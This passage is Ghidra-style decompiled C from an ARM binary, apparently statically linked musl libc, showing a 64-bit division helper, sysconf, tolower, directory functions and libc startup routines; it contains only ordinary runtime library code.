  uint uVar13;
  uint uVar14;
  bool bVar15;
  
  uVar3 = (uint)(d >> 0x20);
  uVar10 = (uint)d;
  uVar4 = (uint)(n >> 0x20);
  uVar1 = (uint)n;
  if (uVar3 < uVar4 || uVar4 - uVar3 < (uint)(uVar10 <= uVar1)) {
    if (uVar3 == 0) {
      iVar6 = LZCOUNT(uVar10) + 0x20;
    }
    else {
      iVar6 = LZCOUNT(uVar3);
    }
    if (uVar4 == 0) {
      iVar2 = LZCOUNT(uVar1) + 0x20;
    }
    else {
      iVar2 = LZCOUNT(uVar4);
    }
    uVar7 = iVar6 - iVar2;
    uVar9 = uVar7 - 0x20;
    uVar8 = 0x20 - uVar7;
    uVar5 = uVar3 << (uVar7 & 0xff) | uVar10 << (uVar9 & 0xff) | uVar10 >> (uVar8 & 0xff);
    uVar10 = uVar10 << (uVar7 & 0xff);
    if (uVar5 < uVar4 || uVar4 - uVar5 < (uint)(uVar10 <= uVar1)) {
      uVar3 = 1 << (uVar9 & 0xff) | 1U >> (uVar8 & 0xff);
      n = CONCAT44(uVar4 - (uVar5 + (uVar1 < uVar10)),uVar1 - uVar10);
      uVar1 = 1 << (uVar7 & 0xff);
    }
    else {
      uVar1 = 0;
      uVar3 = uVar1;
    }
    if (uVar7 != 0) {
      uVar4 = uVar10 >> 1 | uVar5 << 0x1f;
      uVar5 = uVar5 >> 1;
      uVar10 = uVar7;
      do {
        while( true ) {
          uVar13 = (uint)(n >> 0x20);
          uVar14 = (uint)n;
          if (uVar5 < uVar13 || uVar13 - uVar5 < (uint)(uVar4 <= uVar14)) break;
          uVar12 = uVar14 * 2;
          uVar14 = uVar13 * 2 + (uint)CARRY4(uVar14,uVar14);
          n = CONCAT44(uVar14,uVar12);
          uVar10 = uVar10 - 1;
          if (uVar10 == 0) goto LAB_0001446c;
        }
        uVar11 = uVar14 - uVar4;
        uVar12 = uVar11 * 2 + 1;
        uVar14 = (uVar13 - (uVar5 + (uVar14 < uVar4))) * 2 + (uint)CARRY4(uVar11,uVar11) +
                 (uint)(0xfffffffe < uVar11 * 2);
        n = CONCAT44(uVar14,uVar12);
        uVar10 = uVar10 - 1;
      } while (uVar10 != 0);
LAB_0001446c:
      bVar15 = CARRY4(uVar1,uVar12);
      uVar5 = uVar1 + uVar12;
      uVar13 = uVar12 >> (uVar7 & 0xff) | uVar14 << (uVar8 & 0xff) | uVar14 >> (uVar9 & 0xff);
      uVar4 = uVar14 >> (uVar7 & 0xff);
      n = CONCAT44(uVar4,uVar13);
      uVar10 = uVar13 << (uVar7 & 0xff);
      uVar1 = uVar5 - uVar10;
      uVar3 = (uVar3 + uVar14 + (uint)bVar15) -
              ((uVar4 << (uVar7 & 0xff) | uVar13 << (uVar9 & 0xff) | uVar13 >> (uVar8 & 0xff)) +
              (uint)(uVar5 < uVar10));
    }
  }
  else {
    uVar1 = 0;
    uVar3 = uVar1;
  }
  if (rp != (UDItype *)0x0) {
    *rp = n;
  }
  return CONCAT44(uVar3,uVar1);
}

// Function: sysconf @ 000144a8

long sysconf(int __name)

{
  byte bVar1;
  __rlimit_resource_t _Var2;
  uint uVar3;
  int iVar4;
  bool bVar5;
  undefined8 uVar6;
  sysinfo local_148 [4];
  
  if ((0xf8 < (uint)__name) ||
     (_Var2 = (__rlimit_resource_t)*(short *)(DAT_00014668 + 0x144c8 + __name * 2),
     _Var2 == RLIMIT_CPU)) {
    __errno_location();
  }
  if ((int)(_Var2 + RLIMIT_FSIZE) < 0 == SCARRY4(_Var2,1)) {
    return _Var2;
  }
  if ((int)(_Var2 + 0x100) < 0 != SCARRY4(_Var2,0x100)) {
    getrlimit64(_Var2 & 0x3fff,(rlimit *)local_148);
    if (local_148[0].loads[0] == 0xffffffff && local_148[0].uptime == 0xffffffff) {
      return -1;
    }
    bVar5 = local_148[0].loads[0] != 0 ||
            local_148[0].loads[0] < (0x7fffffff < (uint)local_148[0].uptime);
    goto LAB_00014524;
  }
  switch(_Var2 & 0xff) {
  case RLIMIT_FSIZE:
    _Var2 = DAT_00014674;
    break;
  case RLIMIT_DATA:
    _Var2 = 0x20000;
    break;
  case RLIMIT_STACK:
    _Var2 = 0x8000;
    break;
  case RLIMIT_CORE:
    _Var2 = *(__rlimit_resource_t *)(DAT_0001466c + 0x145a8);
    break;
  case __RLIMIT_RSS:
    goto LAB_00014528;
  case __RLIMIT_NPROC:
    goto LAB_00014590;
  case RLIMIT_NOFILE:
LAB_00014590:
    local_148[0].uptime = 1;
    memset(local_148[0].loads,0,0x7c);
    software_interrupt(0);
    iVar4 = 0;
    _Var2 = RLIMIT_CPU;
    do {
      while (bVar1 = *(byte *)((int)local_148[0].loads + iVar4 + -4), bVar1 != 0) {
        *(byte *)((int)local_148[0].loads + iVar4 + -4) = bVar1 & bVar1 - 1;
        _Var2 = _Var2 + RLIMIT_FSIZE;
      }
      iVar4 = iVar4 + 1;
    } while (iVar4 != 0x80);
    break;
  case __RLIMIT_MEMLOCK:
    goto LAB_000145fc;
  case RLIMIT_AS:
LAB_000145fc:
    sysinfo(local_148);
    if (local_148[0].mem_unit == 0) {
      local_148[0].mem_unit = 1;
    }
    if (__name != 0x55) {
      local_148[0].totalram = local_148[0].freeram + local_148[0].bufferram;
    }
    uVar6 = __aeabi_uldivmod((int)((ulonglong)local_148[0].totalram *
                                  (ulonglong)local_148[0].mem_unit),
                             (int)((ulonglong)local_148[0].totalram *
                                   (ulonglong)local_148[0].mem_unit >> 0x20),
                             *(undefined4 *)(DAT_00014670 + 0x14660),0);
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    local_148[0].uptime = (long)uVar6;
    bVar5 = uVar3 != 0 || uVar3 < (0x7fffffff < (uint)local_148[0].uptime);
LAB_00014524:
    if (!bVar5) {
      return local_148[0].uptime;
    }
    goto LAB_00014528;
  case __RLIMIT_LOCKS:
    _Var2 = RLIMIT_CPU;
    break;
  case __RLIMIT_SIGPENDING:
LAB_00014528:
    _Var2 = 0x7fffffff;
  }
  return _Var2;
}

// Function: tolower @ 00014678

int tolower(int __c)

{
  if (__c - 0x41U < 0x1a) {
    __c = __c | 0x20;
  }
  return __c;
}

// Function: tolower_l @ 00014688

int tolower_l(int __c)

{
  if (__c - 0x41U < 0x1a) {
    __c = __c | 0x20;
  }
  return __c;
}

// Function: closedir @ 0001468c

int closedir(DIR *__dirp)

{
  int iVar1;
  
  iVar1 = close(*(int *)(__dirp + 8));
  free(__dirp);
  return iVar1;
}

// Function: opendir @ 000146b0

DIR * opendir(char *__name)

{
  int iVar1;
  DIR *pDVar2;
  
  iVar1 = open(__name,0x84000);
  if (iVar1 < 0) {
    pDVar2 = (DIR *)0x0;
  }
  else {
    pDVar2 = (DIR *)calloc(1,DAT_000146f4);
    if (pDVar2 == (DIR *)0x0) {
      software_interrupt(0);
    }
    else {
      *(int *)(pDVar2 + 8) = iVar1;
    }
  }
  return pDVar2;
}

// Function: readdir64 @ 000146f8

dirent64 * readdir64(DIR *__dirp)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  dirent64 *pdVar4;
  undefined4 uVar5;
  
  if (*(int *)(__dirp + 0x10) <= *(int *)(__dirp + 0xc)) {
    uVar2 = *(uint *)(__dirp + 8);
    software_interrupt(0);
    if ((int)uVar2 < 1) {
      uVar3 = uVar2 + 2;
      if (uVar3 != 0) {
        uVar3 = 1;
      }
      if ((uVar3 & uVar2 >> 0x1f) != 0) {
        __errno_location();
      }
      return (dirent64 *)0x0;
    }
    *(uint *)(__dirp + 0x10) = uVar2;
    *(undefined4 *)(__dirp + 0xc) = 0;
  }
  pdVar4 = (dirent64 *)(__dirp + *(int *)(__dirp + 0xc) + 0x18);
  uVar1 = pdVar4->d_reclen;
  uVar5 = *(undefined4 *)((int)&pdVar4->d_off + 4);
  *(int *)__dirp = (int)pdVar4->d_off;
  *(undefined4 *)(__dirp + 4) = uVar5;
  *(uint *)(__dirp + 0xc) = (uint)uVar1 + *(int *)(__dirp + 0xc);
  return pdVar4;
}

// Function: dummy @ 00014780

void dummy(void)

{
  return;
}

// Function: dummy1 @ 00014784

void dummy1(void)

{
  return;
}

// Function: __init_libc @ 00014788

void __init_libc(int param_1,char *param_2)

{
  int iVar1;
  code *pcVar2;
  char cVar3;
  uint *puVar4;
  void *pvVar5;
  undefined4 *puVar6;
  int iVar7;
  uint uVar8;
  char *pcVar9;
  undefined1 *puVar10;
  undefined1 *puVar11;
  int iVar12;
  undefined1 auStack_c8 [8];
  undefined4 local_c0;
  undefined4 local_b8;
  undefined1 auStack_b0 [24];
  undefined4 local_98;
  int local_84;
  int local_80;
  int local_7c;
  int local_78;
  undefined4 local_70;
  int local_54;
  undefined4 local_4c;
  char *local_34;
  int local_30;
  undefined1 auStack_18 [4];
  
  iVar12 = DAT_00014960;
  memset(auStack_b0,0,0x98);
  iVar12 = iVar12 + 0x147bc;
  **(int **)(iVar12 + DAT_00014964) = param_1;
  iVar7 = 0;
  do {
    iVar1 = iVar7 * 4;
    iVar7 = iVar7 + 1;
  } while (*(int *)(param_1 + iVar1) != 0);
  puVar4 = (uint *)(param_1 + iVar7 * 4);
  uVar8 = DAT_00014968 + 0x147e4;
  *(uint **)(DAT_00014968 + 0x147ec) = puVar4;
  while (puVar10 = (undefined1 *)*puVar4, puVar10 != (undefined1 *)0x0) {
    puVar11 = puVar10;
    if (puVar10 < (undefined1 *)0x26) {
      puVar11 = auStack_18 + (int)puVar10 * 4;
      uVar8 = puVar4[1];
    }
    puVar4 = puVar4 + 2;
    if (puVar10 < (undefined1 *)0x26) {
      *(uint *)(puVar11 + -0x98) = uVar8;
    }
  }
  *(undefined4 *)(DAT_0001496c + 0x14800) = local_70;
  if (local_30 != 0) {
    *(int *)(DAT_00014970 + 0x14814) = local_30;
  }
  *(undefined4 *)(DAT_00014974 + 0x14840) = local_98;
  if ((param_2 == (char *)0x0) && (param_2 = local_34, local_34 == (char *)0x0)) {
    param_2 = (char *)(DAT_00014978 + 0x14840);
  }
  **(undefined4 **)(iVar12 + DAT_0001497c) = param_2;
  puVar6 = *(undefined4 **)(iVar12 + DAT_00014980);
  do {
    *puVar6 = param_2;
    pcVar9 = param_2;
    do {
      param_2 = pcVar9 + 1;
      cVar3 = *pcVar9;
      if (cVar3 == '\0') {
        static_init_tls(auStack_b0);
        dummy1(local_4c);
        if (((local_84 != local_80) || (local_7c != local_78)) || (local_54 != 0)) {
          pvVar5 = memset(auStack_c8,0,0x18);
          local_c0 = 1;
          local_b8 = 2;
          software_interrupt(0);
          if ((int)pvVar5 < 0) {
            pcVar2 = (code *)software_udf(0,0x14904);
            (*pcVar2)();
          }
          iVar12 = 0;
          do {
            if (((*(ushort *)((int)pvVar5 + 6) & 0x20) != 0) &&
               (software_interrupt(0), DAT_00014984 + 0x14918 < 0)) {
              pcVar2 = (code *)software_udf(0,0x14934);
              (*pcVar2)();
            }
            iVar12 = iVar12 + 1;
            pvVar5 = (void *)((int)pvVar5 + 8);
          } while (iVar12 != 3);
          *(undefined1 *)(DAT_0001498c + 0x1495a) = 1;
        }
        return;
      }
      pcVar9 = param_2;
    } while (cVar3 != '/');
  } while( true );
}

// Function: libc_start_init @ 00014990

void libc_start_init(EVP_PKEY_CTX *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  
  iVar1 = DAT_000149c4;
  _init(param_1);
  puVar3 = *(undefined4 **)(iVar1 + 0x149a8 + DAT_000149cc);
  for (puVar2 = *(undefined4 **)(iVar1 + 0x149a8 + DAT_000149c8); puVar2 < puVar3;
      puVar2 = puVar2 + 1) {
    (*(code *)*puVar2)();
  }
  return;
}

// Function: libc_start_main_stage2 @ 000149d0

void libc_start_main_stage2(code *param_1,int param_2,int param_3)

{
  int __status;
  
  libc_start_init();
  __status = (*param_1)(param_2,param_3,param_3 + (param_2 + 1) * 4);
  exit(__status);
}

